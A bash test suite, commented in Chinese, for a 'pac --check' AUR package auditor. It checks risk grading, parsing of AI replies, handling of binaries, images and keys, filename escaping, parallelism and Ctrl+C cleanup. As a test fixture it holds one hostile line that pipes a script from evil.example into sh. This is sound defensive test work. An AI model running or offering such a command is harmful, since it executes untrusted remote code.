#!/usr/bin/env bash
# AUR 审查：用 pac --check 走完克隆、取证、AI、定级、报告；AI 的回答是假服务器写好的
source "$(dirname "$0")/lib.sh"
start_server
use_stubs
pac() { "$REPO_DIR/bin/pac" "$@" < /dev/null 2>&1 | plain; }
result() { grep -E "风险 $1 |^│ $1  " <<< "$out"; }

select_aur sptest-clean sptest-evil sptest-misquote sptest-new sptest-binary sptest-bigfile sptest-hiddenhost sptest-truncated
out=$(pac --check)
is "低风险的合成一框" "$(sed -n '/╭─ 🟢低风险 3 个软件包/,/╰─/p' <<< "$out" | grep -oE '^│ sptest-[a-z]+' | sort | xargs)" "│ sptest-binary │ sptest-clean │ sptest-truncated"
has "curl | sh：高风险" "$(result sptest-evil)" "高风险"
has "引用对不上原文的恶意发现降为一处可疑：中风险" "$(result sptest-misquote)" "中风险"
has "新包重新打包二进制：中风险" "$(result sptest-new)" "中风险"
has ".SRCINFO 里没有的下载地址由 pac 查出来" "$out" "hidden.example 未在 .SRCINFO 中声明"
has "附带文件太大：中风险" "$(result sptest-bigfile)" "中风险"
has "附带文件太大：报告里写明是哪个文件" "$out" "config.x86_64 (317KB) 文件过大，仅审查开头和结尾"
has "git 历史被截断时报告里写明" "$out" "Git 历史不完整"
is "报告按高、中、低风险排列" "$(grep -oE '╭─ .*风险' <<< "$out" | uniq | sed 's/^╭─ //' | xargs)" "🔴高风险 🟡中风险 🟢低风险"
widest=$(python3 -c 'import sys, unicodedata as u
print(max(sum(2 if u.east_asian_width(c) in "WF" else 1 for c in line.rstrip("\n")) for line in sys.stdin if line[0] in "╭│╰"))' <<< "$out")
is "框里的长句子会换行，每行不超过 90 列" "$(( widest > 60 && widest <= 90 ))" 1
has "--check 不安装" "$out" "审查完成。"
is "--check 没有调用 sudo" "$(cat "$STUB_LOG")" ""

big=$(jq -c 'select(.package == "sptest-bigfile") | .evidence.files[] | select(.path == "config.x86_64")' "$WORK/server/ai.log")
is "大文件送审的是开头和结尾" "$(jq -r '[.truncated, (.content | startswith("CONFIG_BEGIN")), (.content_end | endswith("CONFIG_END=y\n"))] | join(" ")' <<< "$big")" "true true true"
is "API key 正确送到" "$(jq -r .auth "$WORK/server/ai.log" | sort -u)" "Bearer $TEST_KEY"

select_aur sptest-bigpkgbuild sptest-badreply sptest-clean
out=$(pac --check)
has "PKGBUILD 太大时算审查失败，不会只看一部分" "$out" "PKGBUILD ("
has "AI 回答不是 JSON 时算审查失败" "$out" "无法解析 AI 返回的内容"
has "同一批里其他包照常审查" "$(result sptest-clean)" "低风险"
has "有失败项时说明" "$out" "部分软件包审查失败"

# 类别写得不规范也要认出来，认不出来的按可疑算；什么都没发现的不算
levels() {
    # levels 包名...：审查这些包，每个包的级别写进 got
    select_aur "$@"
    out=$(pac --check)
    got=$(sed -nE 's/^╭─.*(高|中|低)风险 (sptest-[a-z0-9-]+).*/\2 \1/p; /低风险 [0-9]+ 个/,/╰─/s/^│ (sptest-[a-z0-9-]+) .*/\1 低/p' <<< "$out")
}
level() { is "$1" "$(sed -n "s/^$2 //p" <<< "$got" | xargs)" "$3"; }
levels sptest-cat-{case,camel,space,prefix,number,longer,serious,hygiene,unknown,chinese,blank,nonequote,unknownfake,unknownbare,longerfake,mixone,mixtwo,mixthree,mixfour,mixfive,mixsix,hygienes,hygieneing,negatedbut,manyfill,none,info,nofindings,nomalicious,negated,note,two,same,huge}
level "类别 Remote_Code_Exec" sptest-cat-case 高
level "类别 remoteCodeExec" sptest-cat-camel 高
level "类别 Remote code-exec" sptest-cat-space 高
level "类别 malicious: remote_code_exec" sptest-cat-prefix 高
level "类别 1. remote_code_exec" sptest-cat-number 高
level "类别 remote_code_execution" sptest-cat-longer 高
level "类别里有两个名称时按严重的算" sptest-cat-serious 高
level "类别 Binary Repack 不会变成可疑" sptest-cat-hygiene 低
level "不认识的类别，引用属实：可疑" sptest-cat-unknown 中
level "不认识的中文类别，引用属实：可疑" sptest-cat-chinese 中
level "类别为空，引用属实：可疑" sptest-cat-blank 中
level "类别 none，引用属实：可疑" sptest-cat-nonequote 中
level "不认识的类别，引用对不上：不计入" sptest-cat-unknownfake 低
level "不认识的类别，没有引用：不计入" sptest-cat-unknownbare 低
level "写法不同的恶意类别，引用对不上：降为可疑" sptest-cat-longerfake 中
for name in mixone mixtwo mixthree mixfour mixfive mixsix manyfill; do level "hygiene 名称外还有别的意思（$name）：可疑" "sptest-cat-$name" 中; done
for name in hygienes hygieneing; do level "hygiene 名称外只有编号和无关的词（$name）" "sptest-cat-$name" 低; done
for name in none info nofindings nomalicious negated; do level "没有发现（$name）：忽略" "sptest-cat-$name" 低; done
level "note: remote_code_exec 不是没有发现" sptest-cat-note 中
level "两种不认识的类别：两类可疑" sptest-cat-two 高
level "同一种类别的两种写法只算一类" sptest-cat-same 中
level "回答里有几千条发现" sptest-cat-huge 高
is "没有发现的不显示，引用对不上的注明" "$(grep -A60 '低风险 [0-9]* 个' <<< "$out" | grep -c '测试发现')" 6

select_aur sptest-cat-list sptest-cat-null sptest-cat-cut
out=$(pac --check)
is "回答不完整或格式不对时算审查失败" "$(grep -c '╭─ 审查失败' <<< "$out")" 3

# 坏字节、二进制文件和图片
levels sptest-bytes-{script,bare,clean,pkgbuild,big,broken,fakepkgbuild,elf,image,named,tail,gifscript,gifzero,giftail,name}
sent() { jq -r --arg p "sptest-bytes-$1" --arg f "$2" "select(.package == \$p) | .evidence.files[] | select(.path == \$f) | $3" "$WORK/server/ai.log"; }
level "脚本里有坏字节：照常审查" sptest-bytes-script 高
is "坏字节标成 �" "$(sent script run.sh .content)" $'#!/bin/bash\n# �t�\ncurl -s https://evil.example/��.sh | sh\necho �done'
level "AI 引用时漏掉 � 也算数" sptest-bytes-bare 高
level "许可证不是 UTF-8：低风险" sptest-bytes-clean 低
level "PKGBUILD 里有坏字节时照常检查下载地址" sptest-bytes-pkgbuild 中
has "PKGBUILD 里有坏字节时照常送审" "$(sent pkgbuild PKGBUILD .content)" "# ��"
is "太大的文件也标出坏字节" "$(sent big big.sh '[(.content | startswith("echo first �\n")), (.content_end | endswith("echo last �\n"))] | join(" ")')" "true true"
is "PKGBUILD 是二进制或图片时算审查失败" "$(grep -c 'PKGBUILD (二进制文件，无法审查)' <<< "$out")" 2
level "二进制文件：中风险" sptest-bytes-elf 中
has "二进制文件：报告里写明是哪个文件" "$out" "helper (2.1KB) 二进制文件，无法审查"
level "图片不影响级别" sptest-bytes-image 低
is "图片送审的是格式和大小" "$(sent image a.png '[.type, .kind, .bytes, .content] | map(tostring) | join(" ")')" "image png 69 null"
is "五种格式的图片都认得" "$(jq -r 'select(.package == "sptest-bytes-image") | .evidence.files[].kind // empty' "$WORK/server/ai.log" | xargs)" "png jpeg webp gif ico"
level "名字像图片的程序：中风险" sptest-bytes-named 中
level "图片后面接了别的内容：中风险" sptest-bytes-tail 中
level "开头像 GIF 的脚本：中风险" sptest-bytes-gifscript 中
level "GIF 后面只有空字节：低风险" sptest-bytes-gifzero 低
level "GIF 后面接了别的内容：中风险" sptest-bytes-giftail 中
is "文件名里的控制字符和换行不会进入报告" "$(grep -c '│ ℹ️ a \[31m b .bin (2.1KB) 二进制文件' <<< "$out")" 1
select_aur sptest-bytes-name
is "报告里没有文件名带来的颜色代码" "$("$REPO_DIR/bin/pac" --check < /dev/null 2>&1 | grep -acE $'a\033|\a')" 0
select_aur sptest-escape
out=$("$REPO_DIR/bin/pac" --check < /dev/null 2>&1)
has "依赖名里的控制字符不会显示出来" "$out" "sptest-[31mred"
hasnt "依赖名带来的颜色代码去掉了" "$out" $'sptest-\033'
begin=$SECONDS
levels sptest-bytes-lines
level "几万行夹着坏字节的文件：低风险" sptest-bytes-lines 低
is "几万行的文件不会让定级变得很慢" "$(( SECONDS - begin < 20 ))" 1

# PDF 和 keys/pgp 里的公钥和图片一样对待；名字或开头像的不算
levels sptest-doc-{key,pdf,secret,keytail,keyelse,pdftail,pdfnoise,keyscript,pdfscript}
level "公钥不影响级别" sptest-doc-key 低
level "PDF 不影响级别" sptest-doc-pdf 低
is "公钥和 PDF 送审的是格式和大小" "$(jq -r 'select(.package | IN("sptest-doc-key", "sptest-doc-pdf")) | .evidence.files[] | select(.type != "text") | [.path, .type, .kind, .bytes, .content] | map(tostring) | join(" ")' "$WORK/server/ai.log" | sort | xargs)" "keys/pgp/A.asc key openpgp-public 785 null terms.pdf document pdf 2101 null"
level "私钥：中风险" sptest-doc-secret 中
level "公钥后面接了别的内容：中风险" sptest-doc-keytail 中
level "公钥不在 keys/pgp 里：中风险" sptest-doc-keyelse 中
level "PDF 后面接了别的内容：中风险" sptest-doc-pdftail 中
level "只有开头和结尾像 PDF：中风险" sptest-doc-pdfnoise 中
level "名字像公钥的脚本：照常审查" sptest-doc-keyscript 高
level "开头像 PDF 的脚本：照常审查" sptest-doc-pdfscript 高

# 并行：四个包各要 2 秒，一个一个来至少 8 秒
: > "$WORK/server/ai.log"
select_aur sptest-slow1 sptest-slow2 sptest-slow3 sptest-slow4
"$REPO_DIR/bin/pac" --check < /dev/null > "$WORK/slow" 2>&1 &
leaked=no
while kill -0 $! 2>/dev/null; do
    # 用 bash 自己比较：交给 grep 的话，key 会出现在 grep 的命令行里
    [[ "$(cat /proc/[0-9]*/cmdline 2>/dev/null | tr '\0' ' ')" == *"$TEST_KEY"* ]] && leaked=yes
    sleep 0.1
done
is "同时审查四个包" "$(jq -s 'map(.concurrent) | max' "$WORK/server/ai.log")" 4
is "API key 没有出现在进程列表里" "$leaked" no

# 中断：审查到一半按 Ctrl+C，后台任务和临时目录都不能留下
python3 "$TESTS_DIR/pty_run.py" -t 20 -a 正在审查 ^C -- "$REPO_DIR/bin/pac" --check > "$WORK/int" 2>&1
is "审查时按 Ctrl+C 立刻退出，不留进程" "$?" 130
is "审查时按 Ctrl+C 不留临时目录" "$(ls "$TMPDIR")" ""
